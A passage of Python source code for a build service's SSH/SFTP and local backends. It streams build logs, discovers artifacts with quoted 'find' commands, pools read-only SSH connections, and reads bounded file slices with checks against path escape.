            ssh = open_ssh_connection(**self._connect_kwargs(server))
            # 与 open_binary_file 同款有界不活动超时，理由见其注释。
            sftp = open_sftp_channel(ssh, timeout=SFTP_IO_TIMEOUT_SECONDS)
            version = sftp_build_file_version(sftp, path)
            if version is None:
                raise BuildFileMissingError("构建文件不存在")
            stream = sftp.open(path, "rb")
        except BuildExecutionError:
            _close_quietly(sftp, ssh)
            raise
        except paramiko.AuthenticationException as exc:
            _close_quietly(sftp, ssh)
            raise BuildExecutionError("连接构建服务器失败：SSH 用户名或密码错误") from exc
        except paramiko.PasswordRequiredException as exc:
            _close_quietly(sftp, ssh)
            raise BuildExecutionError("连接构建服务器失败：SSH 私钥需要密码") from exc
        except (paramiko.SSHException, OSError, TimeoutError) as exc:
            _close_quietly(sftp, ssh)
            raise BuildExecutionError(f"读取远端构建文件失败：{exc}") from exc
        def marker_present() -> bool:
            if not done_path:
                return False
            try:
                return sftp_build_file_version(sftp, done_path) is not None
            except Exception:
                # An unknown transport state is not proof of a completed log.
                return False

        try:
            with stream:
                yield BuildLogHandle(
                    stream=stream,
                    version=version,
                    revalidate=lambda: _sftp_probe(sftp, path) or BuildFileVersion(),
                    is_closed=marker_present,
                )
        finally:
            _close_quietly(sftp, ssh)

    def discover_artifacts(
        self, *, server: dict[str, Any], workspace: str, patterns: list[str], newer_than: str = "",
    ) -> list[dict[str, Any]]:
        if not patterns:
            return []
        find_parts = []
        freshness = f"-newer {shlex.quote(newer_than)} " if newer_than else ""
        for pattern in patterns[:20]:
            relative = PurePosixPath(str(pattern))
            parts = relative.parts
            static_parts: list[str] = []
            for part in parts:
                if any(char in part for char in "*?["):
                    break
                static_parts.append(part)
            if len(static_parts) == len(parts) and static_parts:
                static_parts.pop()
            search_root = PurePosixPath(workspace).joinpath(*static_parts)
            remaining_depth = max(1, len(parts) - len(static_parts))
            full_pattern = PurePosixPath(workspace) / relative
            find_parts.append(
                f"find {shlex.quote(str(search_root))} -maxdepth {remaining_depth} "
                f"-path {shlex.quote(str(full_pattern))} -type f {freshness}"
                "-printf '%p\\t%s\\t%TY-%Tm-%TdT%TH:%TM:%TSZ\\n' 2>/dev/null || true"
            )
        command = " ; ".join(find_parts)
        code, out, _err = self._run(server, command, timeout=60)
        if code not in (0, 1):
            return []
        artifacts = []
        seen = set()
        for line in out.splitlines():
            parts = line.split("\t")
            if len(parts) < 3 or parts[0] in seen:
                continue
            seen.add(parts[0])
            artifacts.append({"path": parts[0], "size": int(parts[1] or 0), "mtime": parts[2]})
        artifacts.sort(key=lambda item: item.get("mtime", ""), reverse=True)
        return artifacts[:50]

    def _run_pooled_readonly(
        self,
        server: dict[str, Any],
        command: str,
        timeout: int = 20,
    ) -> tuple[int, str, str]:
        """Run a short read-only command via the bounded SSH connection pool."""
        from foundation.ssh_runtime.executor import ssh_executor

        kwargs = self._connect_kwargs(server)
        hostname = str(kwargs.get("hostname") or "")
        port = int(kwargs.get("port") or 22)
        username = str(kwargs.get("username") or "")
        auth = server.get("auth") if isinstance(server.get("auth"), dict) else {}
        auth_type = str(auth.get("type") or "")
        use_key_auth = auth_type == "key" or bool(kwargs.get("key_filename"))
        pool_cfg = {
            "use_key_auth": use_key_auth,
            "private_key_path": str(kwargs.get("key_filename") or auth.get("path") or "~/.ssh/id_rsa"),
            "password": str(kwargs.get("password") or ""),
            "authorization_scope": f"build:{server.get('id') or hostname}",
        }
        key = connection_pool_key(hostname, port, username, pool_cfg)
        if key is None:
            return self._run(server, command, timeout=timeout)

        def _create():
            client = open_ssh_connection(**kwargs)
            client._gms_pool_key = key
            return client

        def _healthy(client) -> bool:
            transport = client.get_transport() if hasattr(client, "get_transport") else None
            return bool(transport is not None and transport.is_active())

        lease = self._readonly_pool.checkout(key, _create, _healthy)
        if lease is None:
            # Pool saturated: fall back cleanly to one-shot connection.
            return self._run(server, command, timeout=timeout)

        try:
            result = ssh_executor.run(lease, command, timeout=timeout)
            if result.code == -1:
                self._readonly_pool.discard(lease)
                if result.timed_out:
                    raise BuildExecutionError("构建服务器命令执行超时") from TimeoutError(
                        "build command timed out"
                    )
                raise BuildExecutionError("构建服务器命令执行失败") from OSError(
                    "build command failed"
                )
            self._readonly_pool.release(lease)
            return result.code, result.stdout, result.stderr
        except Exception:
            self._readonly_pool.discard(lease)
            raise

    def read_file_lines(
        self,
        server: dict[str, Any],
        workspace_root: str,
        rel_path: str,
        *,
        start_line: int = 1,
        end_line: int = 200,
        timeout: int = 20,
    ) -> dict[str, Any]:
        """Read a bounded line slice from a file under ``workspace_root`` via pooled SSH."""
        remote_root = posixpath.normpath(str(workspace_root or "").strip())
        if not remote_root or not remote_root.startswith("/"):
            raise ValueError("workspace_root must be an absolute POSIX path")
        remote_target = posixpath.normpath(posixpath.join(remote_root, rel_path))
        if remote_target != remote_root and not remote_target.startswith(remote_root + "/"):
            raise ValueError("Resolved remote path escapes SDK root")

        quoted = shlex.quote(remote_target)
        cmd = (
            f"test -f {quoted} && wc -l < {quoted} && printf '__GMS_SRC_SPLIT__\\n' "
            f"&& sed -n '{start_line},{end_line}p' {quoted}"
        )
        code, out_text, err_text = self._run_pooled_readonly(server, cmd, timeout=timeout)
        if code != 0 or "__GMS_SRC_SPLIT__\n" not in (out_text or ""):
            raise LookupError(
                f"Remote SDK file not found or unreadable: {rel_path} ({(err_text or '').strip() or 'missing'})"
            )
        count_part, body_part = out_text.split("__GMS_SRC_SPLIT__\n", 1)
        try:
            total = int(count_part.strip())
        except ValueError:
            total = 0
        body_lines = body_part.splitlines()
        numbered = [f"{start_line + idx}: {line}" for idx, line in enumerate(body_lines)]
        actual_end = start_line + len(body_lines) - 1 if body_lines else start_line - 1
        return {
            "path": rel_path,
            "start_line": start_line,
            "end_line": max(0, actual_end),
            "total_lines": total,
            "truncated": actual_end < total if total else False,
            "source_mode": "ssh",
            "content": "\n".join(numbered),
        }


class LocalBuildBackend(SshTmuxBuildBackend):
    def _run(self, server: dict[str, Any], command: str, timeout: int = 30) -> tuple[int, str, str]:
        # Operator-controlled templates require shell semantics; parameters are validated.
        result = run_local_shell_command(command, timeout=timeout)
        if result.timed_out:
            raise BuildExecutionError("本地构建命令执行超时") from TimeoutError(
                "local build command timed out"
            )
        return result.code, result.stdout, result.stderr

    @contextmanager
    def open_binary_file(
        self, *, server: dict[str, Any], path: str, require_content: bool,
    ):
        """Stream a Controller-local build file as ``(binary stream, size)``."""
        try:
            with open(path, "rb") as stream:
                size = os.fstat(stream.fileno()).st_size
                if require_content and size <= 0:
                    raise BuildExecutionError("构建产物文件为空")
                yield stream, size
        except FileNotFoundError as exc:
            raise BuildFileMissingError("构建文件不存在") from exc
        except OSError as exc:
            raise BuildExecutionError(f"读取本地构建文件失败：{exc}") from exc

    @contextmanager
    def open_log(self, *, server: dict[str, Any], path: str, done_path: str = ""):
        """Stream a Controller-local build log as a ``BuildLogHandle``.

        ``revalidate`` re-stats the same authorized path and ``is_closed``
        checks the launcher's completion marker, so a page can prove the log
        was neither truncated nor replaced and whether it already closed. Only
        opening the path is translated into build errors; a read failure keeps
        its own type for the log reader to classify.
        """
        with ExitStack() as stack:
            try:
                stream = stack.enter_context(open(path, "rb"))
                version = local_build_file_version(path, stream)
            except FileNotFoundError as exc:
                raise BuildFileMissingError("构建文件不存在") from exc
            except OSError as exc:
                raise BuildExecutionError(f"读取本地构建文件失败：{exc}") from exc
            yield BuildLogHandle(
                stream=stream,
                version=version,
                revalidate=lambda: local_build_file_version(path, stream),
                is_closed=lambda: bool(done_path) and os.path.exists(done_path),
                local_identity=True,
            )

    def read_file_lines(
        self,
        server: dict[str, Any],
        workspace_root: str,
        rel_path: str,
        *,
        start_line: int = 1,
        end_line: int = 200,
        timeout: int = 20,
    ) -> dict[str, Any]:
        """Read a bounded line slice from a Controller-local build workspace."""
        from pathlib import Path

        root = Path(workspace_root).resolve()
        if not root.is_dir():
            raise LookupError(f"Local SDK root not found: {workspace_root}")
        target = (root / rel_path).resolve()
        if target != root and not str(target).startswith(str(root) + os.sep):
            raise ValueError("Resolved path escapes SDK root")
        if not target.is_file():
            raise LookupError(f"SDK source file not found: {rel_path}")
        raw_lines = target.read_text(encoding="utf-8", errors="replace").splitlines()
        total = len(raw_lines)
        sliced = raw_lines[start_line - 1 : end_line]
        actual_end = start_line + len(sliced) - 1 if sliced else start_line - 1
        numbered = [f"{start_line + idx}: {line}" for idx, line in enumerate(sliced)]
        return {
            "path": rel_path,
            "start_line": start_line,
            "end_line": max(0, actual_end),
            "total_lines": total,
            "truncated": actual_end < total if total else False,
            "source_mode": "local",
            "content": "\n".join(numbered),
        }
